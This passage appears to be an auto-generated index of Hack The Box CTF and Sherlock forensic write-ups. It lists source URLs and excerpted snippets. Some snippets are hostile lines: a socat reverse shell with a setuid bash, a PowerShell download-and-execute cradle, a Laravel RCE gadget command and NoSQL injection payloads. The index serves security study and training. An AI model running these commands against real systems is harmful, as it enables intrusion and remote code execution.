  - `The script allows us to execute Python code, but with some limitations. For instance, there is a variable called`
  - `, RegEx is used to block words of 4 characters or more and more than 4 distinct special characters.`
  - `It looks like the RegEx to search for 4-character words is not properly defined, since it looks only at the beginning of the string:`
  - `in Python allows to create any object of the current type:`
  - `] Starting local process '/usr/bin/python3': pid 48632`
  - `] Stopped process '/usr/bin/python3' (pid 48632)`

## Unique
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/hardware/unique/

## Up a Stream
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/up-a-stream/

## Urgent
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/urgent/
  - `Content-Transfer-Encoding: base64`
  - `There are two attachments, Base64-encoded. The second one is the most relevant:`

## Userland City
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/userland-city/
  - `. There is a Python script that will trigger Remote Code Execution (RCE) on the server:`
  - `There is a known exploit for Laravel when debug is on:`
  - `CVE-2021-3129`
  - `--phar phar --fast-destruct -o ./exploit.phar monolog/rce1 system id`
  - `laravel-exploits/laravel-ignition-rce.py`
  - `Ncat: Version 7.92 ( https://nmap.org/ncat )`

## Valhalloween
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/valhalloween/
  - `According to the sysmon logs, what is the MD5 hash of the ransomware? (for example: 6ab0e507bcc2fad463959aa8be2d782f)`
  - `Here we must find the MD5 hash of the malicious file (`
  - `The hash we are looking for is`
  - `Based on the hash found, determine the family label of the ransomware in the wild from online reports such as Virus Total, Hybrid Analysis, etc. (for example: wannacry)`
  - `Here, we must input the previous hash in VirusTotal to see if there is a match:`
  - `= "\"schtasks.exe\" /Change /TN \"Microsoft\\Office\\OfficeTelemetryAgentLogOn\" /TR \"\\\"C:\\Program Files\\Microsoft Office\\Office15\\msoia.exe\\\" scan upload\"";`
  - `, but we need to find the process ID. We can filter using the MD5 hash of above and search for`

## Vault-breaker
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/pwn/vault-breaker/
  - `Progress from binary exploitation fundamentals to advanced exploit development in Linux across user space, heap, ARM, kernel, and browser targets.`
  - `. Let’s check some steps with GDB:`
  - `with null bytes. After that, we only need to request the encrypted flag. All of this can be automated with a Python script:`

## Verilicious
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/verilicious/
  - `We are given the following Python source code that encrypts the flag:`
  - `'openssl rsa -in privkey.pem -pubout -out pubkey.p`

## VHDLock
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/hardware/vhdlock/

## Vitrium Stash
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/vitrium-stash/
  - `We are given the Python source code of the server:`
  - `The DSA implementation is almost correct. The weird thing is that the algorithm signs the message itself, and not a hash digest:`
  - `is a hash function such as SHA256.`
  - `So, we must somehow exploit this bug to find the signature for a message`
  - `Since there is no hash function, the signature`
  - `#!/usr/bin/env python3`

## wafwaf
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/wafwaf/
- Techniques indexées : WAF Bypass, SQL Injection
  - `The first thing we notice is a clear SQL injection:`
  - `This function constructs this RegEx:`
  - `If the RegEx matches nothing, then the waf decodes the JSON data and returns.`
  - `curl <IP>:58795 -d 0,01s user 0,00s system 0% cpu 5,126 total`
  - `curl <IP>:58795 -d 0,01s user 0,01s system 19% cpu 0,091 total`
  - `that performs the WAF bypass we need to perform the SQLi attack. These queries will give the flag:`

## Waiting List
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/waiting-list/
  - `We are provided with the server source code in Python (`
  - `'Invalid payload.`
  - `). In order to sign messages, it uses SHA1 as hash function and computes:`
  - `We can use Python to generate the matrix substituting the values above:`

## Walkie Hackie
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/hardware/walkie-hackie/
  - `At this point, we can use “Extract symbols” to get the signal pulses encoded as bits. Once we hae this, we can transform bits to hexadecimal format with a Python / Bash`

## Watersnake
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/watersnake/
- Techniques indexées : Java Deserialization, SnakeYAML
  - `CVE-2022-1471`
  - `). We can find some explanation and how to exploit it in`
  - `Now, we can use the following YAML payload, which will run the`
  - `Ncat: Version 7.94 ( https://nmap.org/ncat )`
  - `User-Agent: curl/7.74.0`

## Weak RSA
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/weak-rsa/
- Techniques indexées : RSA Small Key, Factorization
  - `Python module to extract the private exponent`

## Weather App
- Source : `hallenges/README.md` — https://s-3ntinel.github.io/hackthebox/challenges/web/weather_app/weather_app.html
- Techniques indexées : SSRF, SQL Injection
  - `sql injection`
  - `I’m not going to use the docker instance. I’m going to use VSCode to run the app in`
  - `Exploit methodology`
  - `If we have an ability to register then we can craft a payload for an`
  - `Request splitting, CRLF injection explained`
  - `injection already.`
  - `body we are going to use our payload to trigger an`
  - `#!/usr/bin/python3`

## WIDE
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/wide/
  - `with some strings:`

## Widescreen
- Source : `hallenges/README.md` — https://github.com/Hackplayers/hackthebox-writeups/tree/master/challenges/stego

## Wild Goose Hunt
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/wild-goose-hunt/
- Techniques indexées : NoSQL Injection, Regex Extraction
  - `Therefore, we are able to exploit a NoSQL injection using payloads like the ones found in`
  - `For instance, we can bypass authentication:`
  - `. This time, we have an oracle because when the password matches the RegEx, we will be logged in successfully; and if not, the login will fail:`
  - `'{"password":{"$regex":"HTB.*"},"username":"admin"}'`
  - `'{"password":{"$regex":"HTX.*"},"username":"admin"}'`

## Wrong Spooky Season
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/wrong-spooky-season/
- Techniques indexées : PCAP Analysis, Reverse Shell Detection
  - `'socat TCP:<IP>:1337 EXEC:sh'`
  - `chmod +s /bin/bash`
  - `The above payload must be the flag somewhat encoded. Let’s try to execute the middle section:`
  - `It looks to be Base64-encoded data.`
  - `If we decode the above payload, we will find the flag:`

## You Cant C Me
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/you-cant-c-me/

## Zombie Rolled
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/zombie-rolled/
  - `We are given the Python source code to encrypt the flag:`
  - `, its SHA256 hash`
  - `or a lattice-based technique, since the flag has at most 64 bytes (512 bits) and the SHA256 hash is a 256-bit integer, whereas`

## Zombiedote, Zombienator, Antidote, Dragon Army, Sound of Silence, Maze of Mist, Kernel Adventures: Part 1, Lesson, Nowhere to go, Oxidized ROP, Pixel Audio, Hunting, Regularity, Picture Magic, Sick ROP, Dead or Alive, Fake Snake, Ancient Interface
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/pwn/ancient-interface/
- Techniques indexées : Zombiedote, Zombienator, Antidote, Dragon Army, Sound of Silence, Maze of Mist, Kernel Adventures: Part 1, Lesson, Nowhere to go, Oxidized ROP, Pixel Audio, Hunting, Regularity, Picture Magic, Sick ROP, Dead or Alive, Fake Snake, Ancient Interface
  - `Let’s see how many bytes we must enter to control the return address. For that, we must attach GDB to the Python exploit, since alarms in GDB won’t cause`
  - `In order to exploit the Buffer Overflow vulnerability, we need to set a lot of alarms to tell`
  - `Great! We have crashed the program with a Buffer Overflow vulnerability.`
  - `Progress from binary exploitation fundamentals to advanced exploit development in Linux across user space, heap, ARM, kernel, and browser targets.`
  - `Exploit strategy`
  - `├── build-docker.sh`
  - `// gcc ancient_interface.c -lrt -no-pie -s -o anci`
  - `was vulnerable to Integer Overflow, so that entering a negative number will give us the ability to use`

## baby quick maffs
- Source : `hallenges/crypto/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/baby-quick-maffs/
  - `Python implementation`
  - `We are given a Python script to encrypt the flag, and we are given the`
  - `Here is a Python script to solve the challenge:`

## A Nightmare On Math Street
- Source : `hallenges/misc/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/a-nightmare-on-math-street/
  - `in Python. The key is to replace each`
  - `can use the conventional operation order in the tweaked expression but satisfies the inverse order that the challenge requires. In Python, this approach takes just a few lines:`
  - `#!/usr/bin/env python3`
  - `'Usage: python3`

## Fleet Management, Blacksmith, HTB Console, Entity, Leet Test, Format, Bat Computer, Space pirate: Retribution, No Return, Spooky Time, Shooting star, Great Old Talisman
- Source : `hallenges/pwn/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/pwn/
- Techniques indexées : Fleet Management, Blacksmith, HTB Console, Entity, Leet Test, Format, Bat Computer, Space pirate: Retribution, No Return, Spooky Time, Shooting star, Great Old Talisman
  - `64-bit binary. Heap exploitation. Buffer Overflow. Floating point numbers. Canary bypass. ret2libc. Oracle`
  - `64-bit binary. Buffer Overflow. Threads. Canary bypass. ret2libc`
  - `64-bit binary. Buffer Overflow. Integer Overflow. Alphanumeric shellcode`
  - `64-bit binary. Buffer Overflow. PIE and ASLR bypass. Special ROP chain. ret2libc`
  - `64-bit binary. Buffer Overflow. ret2libc. Bypass PIE and ASLR`
  - `64-bit static binary. Buffer Overflow. SROP and`
  - `64-bit binary. Buffer Overflow. ret2reg. Shellcode`
  - `64-bit binary. Rust. Buffer Overflow. Unicode characters. Local variable modification`

## Space pirate: Entrypoint
- Source : `hallenges/pwn/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/pwn/space-pirate-entrypoint/
- Techniques indexées : Buffer Overflow, Basic ROP
  - `Progress from binary exploitation fundamentals to advanced exploit development in Linux across user space, heap, ARM, kernel, and browser targets.`
  - `. Let’s use GDB to find it:`
  - `We have it. Let’s exploit the remote instance then:`

## Space pirate: Going Deeper
- Source : `hallenges/pwn/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/pwn/space-pirate-going-deeper/
- Techniques indexées : Stack Overflow, ROP
  - `There exists a Buffer Overflow vulnerability. Notice that`
  - `Progress from binary exploitation fundamentals to advanced exploit development in Linux across user space, heap, ARM, kernel, and browser targets.`
  - `It crashes, which means that the return address got modified and the execution flow broke. Let’s use GDB to see how we can control the return address:`
  - `. In order to send this address, it must be formatted as bytes (little-endian format). Let’s exploit it locally:`
  - `. This means that we only have one byte overflow, but it is enough to redirect code execution. For instance, we can point`
  - `). Let’s use Python and`
  - `to develop the exploit. We can test it locally:`
  - `The full exploit script can be found in here:`

## [Blog](https://roylau98.github.io/writeups/)
- Source : `herlocks/README.md` — https://roylau98.github.io/writeups/
- Techniques indexées : Lockpick 3.0, Lockpick 4.0

## [GitHub](https://github.com/CyberKatalyst/HackTheBox)
- Source : `herlocks/README.md` — https://github.com/CyberKatalyst/HackTheBox

## [GitHub](https://github.com/h0ny/HackTheBox-Sherlocks-Writeups)
- Source : `herlocks/README.md` — https://github.com/h0ny/HackTheBox-Sherlocks-Writeups

## [HackTheBox Sherlocks Write-up] Logjammer
- Source : `herlocks/README.md` — https://medium.com/@chaoskist/htb-sherlocks-write-up-logjammer-5474d716ce66
- Techniques indexées : Windows Event Logs (Security, System, Defender, Firewall, PowerShell), scheduled tasks
  - `Metasploit C2 Bypass`
  - `Rule was for C2 bypass mean an internal network needed to be interact with external network so it is outbound traffic`

## [HackTheBox Sherlocks Write-up] Nubilum-2
- Source : `herlocks/README.md` — https://medium.com/@chaoskist/htb-sherlocks-write-up-nubilum-2-d2a6d6aba3aa
- Techniques indexées : AWS cloud forensics, advanced cloud investigation
  - `I will proceed with `python3 aws-cloudtrail2sof-elk.py -r 949622803460/ -w output.json -f` which will process all logs inside cloudtrail directory and save it as a single json file`
  - `> _Task 1: What was the originating IP address the Threat Actor (TA) used to infiltrate the Forela’s AWS account?_`
  - `It appears that there is a substantial amount of AWS CloudTrail logging activity to review.`
  - `arn:aws:kms:us-east-1:263954014653:key/mrk-85e24f85d964469cba9e4589335dd0f4`

## [HTB Sherlocks Write-up] CrownJewel-1
- Source : `herlocks/README.md` — https://systemweakness.com/htb-sherlocks-write-up-crownjewel-1-0d380f22a2ba
- Techniques indexées : Lateral movement detection, Pass-the-Hash

## BFT
- Source : `herlocks/README.md` — https://0xdf.gitlab.io/2024/04/17/htb-sherlock-bft.html
- Techniques indexées : Master File Table (MFT) analysis, Zimmerman tools, ZoneID
  - `Python 3.11.7 (main, Dec 8 2023, 18:56:58) [GCC 11.4.0] on linux`
  - `I’ll also use HxD as a Windows hex editor that comes with Flare as well as Python for some file carving.`
  - `It isn’t easy to copy and paste the raw bytes out of here, but I’ll turn to Python. I’ll open a terminal and read in the file:`

## Campfire-1
- Source : `herlocks/README.md` — https://0xdf.gitlab.io/2024/06/24/htb-sherlock-campfire-1.html
- Techniques indexées : Kerberoasting detection, PowerView, Rubeus, Event ID 4769
  - `) to convert the event log files to JSON. This is nice because it’s a Python script so it runs on Linux.`
  - `Hash: F6B4ABCD`
  - `"ScriptBlockText": "powershell -ep bypass"`
  - `Hash: 5873E24B`

## Campfire-2
- Source : `herlocks/README.md` — https://0xdf.gitlab.io/2024/07/26/htb-sherlock-campfire-2.html
- Techniques indexées : AS-REP Roasting, event log analysis, compromised accounts

## Constellation
- Source : `herlocks/README.md` — https://0xdf.gitlab.io/2024/06/05/htb-sherlock-constellation.html
- Techniques indexées : Insider threat, URL forensics, Discord/Google timeline
  - `The instructions are to SSH into a server, use`
  - `exiftool NDA_Instructions.pdf`
  - `ExifTool Version Number : 12.40`
  - `parameter, which is a base64-encoded representation of four values, a 32-byte int and three “varints” (variable size, map to unsigned ints). The first two of these values`

## Einlansen
- Source : `herlocks/README.md` — https://forum.hackthebox.com/

## Fragility
- Source : `herlocks/README.md` — https://forum.hackthebox.com/t/fragility-sherlock-labs/315895
- Techniques indexées : Exfiltrated file analysis, secret message decoding

## HackTheBox Sherlock: TickTock
- Source : `herlocks/README.md` — https://medium.com/@johnniketas/hackthebox-sherlock-ticktock-d89b229bf573
- Techniques indexées : Spear-phishing investigation, email forensics
  - `Since it’s a binary file I’ll have to run strings against it, converting it to 16-bit little endian:`
  - `strings -e l './ProgramData/Microsoft/Windows Defender/Support/MPLog-07102015-052145.log' | less -S`
  - `Searching for ‘merlin’, allows me to find the sha1 and sha2 hash of merlin.exe:`
  - `I find a the above Base64 encoded PowerShell command. Decoding it displays the following:`

## HACKTHEBOX SHERLOCKS | TRACER
- Source : `herlocks/README.md` — https://medium.com/@ahmad77.omari77/hackthebox-sherlocks-tracer-4f202b9548dd
- Techniques indexées : PsExec detection, SOC alert investigation, lateral movement

## Heartbreaker-Denouement
- Source : `herlocks/README.md` — https://github.com/septdney/htb-sherlock-heartbreaker-denouement
- Techniques indexées : CloudTrail log parsing, ELK stack analysis
  - `Docker, Docker engine`
  - `git clone https://github.com/septdney/htb-sherlock-heartbreaker-denouement.git`
  - `I'm using Elasticsearch and Python for its ease of use. None of this is particularly secure nor stable, it is not meant for production, only for solving the challenge on your PC.`
  - `Python3, pip`
  - `$ docker compose up -d`
  - `$ python3 Heartbreaker-Denouement.py $PWD`

## HTB Heartbreaker-Continuum Writeup
- Source : `herlocks/README.md` — https://medium.com/@mattv0/htb-heartbreaker-continuum-writeup-3c0bcb311956
- Techniques indexées : PEStudio, Ghidra code analysis, VirusTotal, MITRE ATT&CK mapping
  - `**Question:** To accurately reference and identify the suspicious binary, please provide its SHA256 hash.`
  - `We can use a tool like [**CyberChef**](https://cyberchef.org/) to reverse the script and decode the Base64 algorithm to obtain the human-readable script utilized by the executable:`
  - `Step 1: Reverse Base64 code`
  - `Step 2: Decode from Base64`
  - `**Answer:** Base64`

## i-like-to
- Source : `herlocks/README.md` — https://0xdf.gitlab.io/2023/11/17/htb-sherlock-i-like-to.html
- Techniques indexées : MOVEit Transfer compromise, CVE investigation
  - `2023-07-12 10:11:16 <IP> GET /.git/HEAD - 443 - <IP> Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html) - 404 0 2 48`
  - `2023-07-12 10:11:16 <IP> GET /.git/HEAD - 80 - <IP> Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html) - 404 0 2 91`
  - `2023-07-12 10:11:15 <IP> OPTIONS / - 80 - <IP> Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html) - 200 0 0 101`
  - `2023-07-12 10:11:15 <IP> GET /nmaplowercheck1689156596 - 80 - <IP> Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html) - 404 0 2 128`
  - `2023-07-12 10:11:15 <IP> GET / - 80 - <IP> Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html) - 302 0 0 135`
  - `2023-07-12 10:11:15 <IP> POST / - 80 - <IP> Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html) - 302 0 0 156`
  - `2023-07-12 10:11:15 <IP> GET /robots.txt - 80 - <IP> Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html) - 404 0 2 80`
  - `2023-07-12 10:11:15 <IP> OPTIONS / - 80 - <IP> Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html) - 200 0 0 80`

## JenkreadD
- Source : `herlocks/README.md` — https://www.hackthebox.com/blog/sherlocks

## JingleBell
- Source : `herlocks/README.md` — https://github.com/abubakar-shahid/HackTheBox-Sherlocks-Writeups

## Jinkies
- Source : `herlocks/README.md` — https://github.com/warlocksmurf/HTBSherlock-writeups

## LATUS
- Source : `herlocks/README.md` — https://forum.hackthebox.com/t/sherlock-latus-help/326838

## Lockpick
- Source : `herlocks/README.md` — https://thamizhiniyancs.gitbook.io/writeups/hackthebox/sherlocks/malware-analysis/easy/heartbreaker-continuum
- Techniques indexées : Ransomware analysis, encryption key recovery
  - `To accurately reference and identify the suspicious binary, please provide its SHA256 hash.`
  - `to get the SHA256 hash of the given executable. You can download`
  - `, you can find the SHA256 hash under the`
  - `to extract all the strings in the given executable. You can download`

## Lockpick 2.0
- Source : `herlocks/README.md` — https://thamizhiniyancs.gitbook.io/writeups/hackthebox/sherlocks
- Techniques indexées : Advanced ransomware, key recovery techniques

## Lockpick 3.0
- Source : `herlocks/README.md` — https://roylau98.github.io/writeups/sherlockLockpick3
- Techniques indexées : Advanced ransomware variant, increased threat actor skillset
  - `Please confirm the file hash of the malware? (MD5)`
  - `to compute the MD5 hash.`
  - `We can use the strings utility to find the xor string within the *.vmem file. This is done by using the command`
  - `strings.exe -n 8 <file location> | findstr "ubuntu-client"`
  - `What is the API endpoint utilised for upload of files?`
  - `There are two references to the decrypted domain in two different function. The first function is responsible for retrieving the key, while the other was used to upload files.`
  - `: https[://]plankton-app-3qigq[.]ondigitalocean[.]app/upload/`

## Lockpick 4.0
- Source : `herlocks/README.md` — https://roylau98.github.io/writeups/sherlockLockpick4
- Techniques indexées : Latest ransomware evolution, key recovery
  - `Inside contains two different base64 strings (b64s and b64img).`
  - `What is the MD5 hash of the first file the ransomware writes to disk?`
  - `Note that based on the sequence b64img is first dropped onto the disk. We can thus get the MD5 hash using the command`
  - `Bypass-GondorGate`
  - `The C# code also contains the following lines of code. Notably we see references to two alternate data streams (ADS); lolbin and payload.`
  - `The two files are saved as lolbin (msmpeng.exe) and payload(mpsvc.dll).`
  - `is a pointer to a buffer to receive the plaintext. This is located at 0x17ECFFA6ED0.`
  - `What is the MITRE ATT&CK ID the ransomware uses to run its final payload?`

## Loggy
- Source : `herlocks/README.md` — https://github.com/jon-brandy/hackthebox/blob/main/Categories/Sherlocks/Loggy/README.md
- Techniques indexées : Log aggregation and analysis, timeline construction
  - `For our initial analysis, let's load the hash to threat intelligence tool so we obtain additional info regarding this file.`
  - `Baseed on our previous identification, we know that we are dealing with golang binary. To identify the compiler version, we can just strings the binary and filter for`
  - `But at this investigation I used strings only, because my Binary Ninja is licensed free 😭`
  - `USING STRINGS`

## Nuts
- Source : `herlocks/README.md` — https://itsrad.io/blog/2025/Nuts-Write-Up/
- Techniques indexées : File forensics, forensic image analysis
  - `’s hash. I began to wonder if I could use other files’ hashes to identify the malware family on VirusTotal, and then use that information to pivot to the hash of`
  - `Task 9: Following the security settings alteration, the attacker downloaded a malicious file to ensure continued access to the system. Provide the SHA1 hash of this file.`
  - `If you just want the to know where I found the hash, skip to`
  - `The question is asking for the SHA1 hash of`
  - `, the file downloaded by the malicious script. The first thing I did was see if I could find a copy of the file to hash.`
  - `and recorded it’s hash. I used`
  - `and they contained some interesting information, but no hash.`
  - `that might have recorded its hash, so I searched every file with grep.`

## OpTinselTrace-1
- Source : `herlocks/README.md` — https://github.com/warlocksmurf/HTBSherlock-writeups/blob/main/optinseltrace2023-sherlock/README.md
- Techniques indexées : Christmas-themed APT, initial access analysis

## OpTinselTrace-2
- Source : `herlocks/README.md` — https://github.com/Miranda-Bai/Sherlocks
- Techniques indexées : Lateral movement, persistence mechanisms

## OpTinselTrace-3 — Hack The Box Sherlock Writeup
- Source : `herlocks/README.md` — https://medium.com/@ari.null/optinseltrace-3-hack-the-box-sherlock-writeup-dae64f3512fe
- Techniques indexées : Volatility3, Chainsaw, memory + event log correlation
  - `alias v="python3 ~/Projects/github.com/volatilityfoundation/volatility3/vol.py -f santaclaus.bin"`
  - `Volatility can be used to dump the file by providing the virtual address of the file: `v windows.dumpfiles — virtaddr 0xa48df8fb42a0``
  - `exiftool click_for_present.lnk`
  - `ExifTool Version Number : 12.57`
  - `exiftool PresentForNaughtyChild.exe`

## Pikaptcha
- Source : `herlocks/README.md` — https://0xdf.gitlab.io/2024/10/22/htb-sherlock-pikaptcha.html
- Techniques indexées : Registry Explorer, NetworkMiner, PowerShell run dialog abuse, fake CAPTCHA
  - `The payload which was executed initially downloaded a PowerShell script and executed it in memory. What is sha256 hash of the script?`
  - `— John Hammond (@_JohnHammond)`
  - `At what time in UTC did the malicious payload execute?`
  - `Attacker hosted a malicious Captcha to lure in users. What is the name of the function which contains the malicious payload to be pasted in victim’s clipboard?`
  - `Another that calls that function to write the payload to the clipboard (Task 6):`
  - ``powershell -NoP -NonI -W Hidden -Exec Bypass -Command "IEX(New-Object Net.WebClient).DownloadString('http://<IP>/office2024install.ps1')"``
  - `. Then it downloads BloodHound.`
  - `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "IEX(New-Object Net.WebClient).DownloadString('http://<IP>/office2024install.ps1')"\1`

## ProcNet — HTB Sherlock Write-up
- Source : `herlocks/README.md` — https://medium.com/@d3lt4labs/procnet-htb-sherlock-write-up-94b0558bf47d
- Techniques indexées : Network traffic analysis, malware investigation, API data capture
  - `Now we can get the hash of the file;`

## Reaper
- Source : `herlocks/README.md` — https://0xdf.gitlab.io/2024/08/22/htb-sherlock-reaper.html
- Techniques indexées : NTLM relay attack, LLMNR response poisoning, Security Log
  - `Which user account’s hash was stolen by attacker?`
  - `The name of the PCAP implies that I am looking for an NTLM relay attack.`

## Recollection
- Source : `herlocks/README.md` — https://github.com/jon-brandy/hackthebox/blob/main/Categories/Sherlocks/Recollection/README.md
- Techniques indexées : Memory forensics, Volatility, process analysis
  - `An imphash (import hash) value is a hash function generated from the characteristics of a binary executable file's imported functions.`
  - `Using volatility to do RAM forensic.`
  - `To do RAM forensic, first we need to identify the correct profile. We can use volatility to identify it using plugin`
  - `. In volatility to list registry keys we can use plugin`
  - `plugin, we can identify an executeable file with a hash lookalike values as it's name.`
  - `In volatility, we can dump that using plugin`
  - `python3 ../../volatility3/vol.py -f recollection.bin -o . windows.memmap --dump --pid 2380`
  - `Then, let's strings the .dmp file and search for`

## Safecracker
- Source : `herlocks/README.md` — https://adeadfed.com/posts/htb-sherlock-safecracker-writeup/
  - `What is the XOR key used for the encrypted strings?`
  - `Looking at its bytes and strings also shows that this is, in fact, an`
  - `was compiled with GCC.`
  - `Let’s automate the count by writing a simple Python 3 script, which will search for all instances of the extension bytes in the MFT, extract them, and print out the unique ones.`
  - `is missing from the list, returned by the Python script.`
  - `function itself is pretty straightforward. First, it allocates a memory buffer of`
  - `Well, it decodes two hex-encoded strings,`
  - `module (OpenSSL C code).`

## SmartyPants
- Source : `herlocks/README.md` — https://github.com/jon-brandy/hackthebox
- Techniques indexées : Windows RDP event logs, Smart Screen debug logs
  - `Hash cracking with John and Hashcat`
  - `Nmap open port identification with Tshark`
  - `Buffer overflow exploitation`
  - `Buffer overflow basics`
  - `Base64 encoded payload`
  - `Rust buffer overflow`
  - `Docker privesc via GTFOBins`
  - `Server-side template injection (SSTI)`

## Unit42
- Source : `herlocks/README.md` — https://0xdf.gitlab.io/2024/04/11/htb-sherlock-unit42.html
- Techniques indexées : Sysmon logs, UltraVNC backdoor, Palo Alto Unit42 campaign

## 126
- Source : `ppsec-video-index.md` — https://github.com/IppSec/PowerSiem

## 153
- Source : `ppsec-video-index.md` — https://github.com/IppSec/ippsec.github.io
  - `To update the dataset do the following (assuming you have git cli and python3)`
  - `git clone https://github.com/IppSec/ippsec.github.io.git ippsec`
  - `Or you can use the SSH link if you prefer`
  - `python3 yt_crawl.py -g -a [put your api key here]`
  - `python3 yt_crawl.py -d 8 -g`
  - `with the HTB App Token.`

## 166
- Source : `ppsec-video-index.md` — https://github.com/IppSec/forward-shell
  - `payload in the WebShell.RunRawCmd - If you need to do anything special to format the command, for example place it in a serialized format for deserialization attacks.`
  - `IP Address within the WebShell.`

## 21
- Source : `ppsec-video-index.md` — https://github.com/IppSec/ctf-scripts

## 234
- Source : `ppsec-video-index.md` — https://github.com/IppSec/parrot-build
  - `Make sure we have a sudo token (sudo whoami) — or run the playbook with`
  - `Evil-Winrm/Certipy/SharpCollection/CME/Impacket, will make a video for these soon`
  - `sudo apt install -y pipx`
  - `Clone and enter the repo (git clone)`

## 43
- Source : `ppsec-video-index.md` — https://github.com/IppSec/evil-cups

## 8
- Source : `ppsec-video-index.md` — https://github.com/IppSec/Jarmis

## [dataset.json](https://github.com/IppSec/ippsec.github.io/blob/master/dataset.json)
- Source : `ppsec-video-index.md` — https://github.com/IppSec/ippsec.github.io/blob/master/dataset.json

## [github.com/IppSec](https://github.com/IppSec)
- Source : `ppsec-video-index.md` — https://github.com/IppSec

## [ippsec.rocks/contributions](https://ippsec.rocks/contributions/)
- Source : `ppsec-video-index.md` — https://ippsec.rocks/contributions/

## [ippsec.rocks](https://ippsec.rocks)
- Source : `ppsec-video-index.md` — https://ippsec.rocks

## [youtube.com/ippsec](https://youtube.com/ippsec)
- Source : `ppsec-video-index.md` — https://youtube.com/ippsec

## 2023
- Source : `tf-events/README.md` — https://github.com/hackthebox/htboo-ctf-2023
  - `SSRF filter bypass`
  - `Golang templates SSTI to LFI.`
  - `buffer overflow and`
  - `MongoDB noSQL authentication bypass`
  - `XSS to blind command injection`
  - `pwn 101 lesson`
  - `due to limited payload size`
  - `disassemble or decompile Python 3.11 bytecode in order to reverse the operations used by a flag checker.`

## 2023
- Source : `tf-events/README.md` — https://github.com/hackthebox/uni-ctf-2023
  - `SQL injection via CRLF injection`
  - `Race condition via reDos, open-redirect in Nuxt.js to perofrm CSRF and leak OAuth 2 access token, RCE in Reportlab`
  - `Dotnet deserialisaiton via SQL injection`

## 2024
- Source : `tf-events/README.md` — https://github.com/hackthebox/hacktheboo-2024
  - `Find the payload embedded in an lnk file and decoding it using base64.`
  - `Basic Buffer Overflow`
  - `Client side JWT signing`
  - `Union SQL Injection`
  - `Blind Command Injection`
  - `Standard strings challenge`
  - `Integer overflow`

## 2024
- Source : `tf-events/README.md` — https://github.com/hackthebox/cyber-apocalypse-2024
- Techniques indexées : 5,730 teams
  - `SQL injection to extract and crack bcrypt password hash`
  - `HAProxy CVE-2023-45539 => python_jwt CVE-2022-39227`
  - `Memcached injection into deserialization RCE with size limit`
  - `IV recovery in TEA-CBC mode, exploit equivalent keys attack`
  - `Find collisions in a custom hash consisting of linear operations`
  - `SSH logs and bash history analysis`
  - `Implement an algorithm for min,max values in Python bytecode`
  - `Abusing Python`

## 2024
- Source : `tf-events/README.md` — https://github.com/hackthebox/business-ctf-2024
- Techniques indexées : 1,000+ teams
  - `exploit -> LFI -> GraphQL SQLi -> regex bypass -> RCE`
  - `CRLF injection -> header injection -> cache poisoning -> CSRF -> LFI + SQLi -> beat JWT protection`
  - `LM context injection with path-traversal, LM code completion RCE.`
  - `SSRF exfiltrate private NPM registry token, RCE via supply-chain attack`
  - `Buffer overflow with missing gadgets, complicating leaking and exploitation`
  - `PHAR deserialization -> config injection -> command injection`
  - `Connect to a socket via nc and send answers`
  - `Analyse a JavaScript file to find a backdoor using invisible characters and use the backdoor for RCE`

## 2024
- Source : `tf-events/README.md` — https://github.com/hackthebox/university-ctf-2024
- Techniques indexées : Dec 13-15, 2024
  - `IDOR in LFI into LFI in markdown parser`
  - `Email parser inconsistency, HTML sanitization bypass, RCE through prototype pollution`
  - `Uninitialized buffer address leak then one_gadget ret2libc`
  - `Heap UAF for arb write to gain RCE`
  - `Bypassing modern Glibc heap mitigations to gain RCE via exit_funcs`
  - `JKU claim misuse and OTP validation bypass`

## 2024
- Source : `tf-events/README.md` — https://github.com/hackthebox/hhv-ctf-2024
  - `Modify an MD5 hash in flash memory to bypass security.`
  - `Bypass a hardware bug on the 6502 by writing 6502 assembly.`

## 2025
- Source : `tf-events/README.md` — https://github.com/hackthebox/holmes-2025
  - `5: The Payload`

## 2025
- Source : `tf-events/README.md` — https://github.com/hackthebox/cyber-apocalypse-2025
- Techniques indexées : Mar 21-26, 2025
